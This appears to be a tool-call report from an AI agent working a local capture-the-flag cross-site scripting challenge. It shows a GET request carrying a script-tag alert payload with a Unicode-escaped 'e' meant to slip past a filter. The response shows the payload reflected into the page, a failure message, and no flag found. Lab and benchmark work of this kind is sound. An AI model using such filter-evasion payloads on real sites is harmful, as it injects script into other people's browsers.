# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-a158c729daa284ff98857095
- **Identifier**: payload_unicode_escape_alert

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
keyword: flag
max-body-size: 4096
max-requests: 100
method: GET
query:
    name: <script>al\u0065rt('XSS')</script>
redirect-times: 3
runtime_id: 32d2ac2e-c558-4a96-801a-b763bdcbd74f
save-packet: true
timeout: 10
url: http://127.0.0.1:32982/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 923,
  "duration_ms": 224,
  "filter_reason": "",
  "filtered": false,
  "keyword": "flag",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32982/page
[info] request packet (234 bytes):
GET /page?name=%3Cscript%3Eal%5Cu0065rt%28%27XSS%27%29%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1:32982
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.0 200 OK (body size: 923)
[info] request packet [size:234], full request saved to file: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/temp/http-request-3122126631.txt
[info] response packet [size:1099] saved to /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/temp/http-response-2843823087.txt
[info] response packet (1099 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sat, 12 Dec 2026 10:50:23 GMT
Content-Length: 923


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <script>al\u0065rt('XSS')</script>>
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [name]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.
[info] searching keyword pattern: flag
[info] keyword match: not found in response (1099 bytes). The HTTP response is still shown above; verify keyword spelling/case or retry without keyword to inspect the normal response preview.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261212-153931_pid578303/aispace/1503_session_20261212_32d2a/task_react-http12700132982the_main_goal_i-3Mrwom1U/tool_calls/5_do_http_request_payload_unicode_escape_alert/manifest.json)
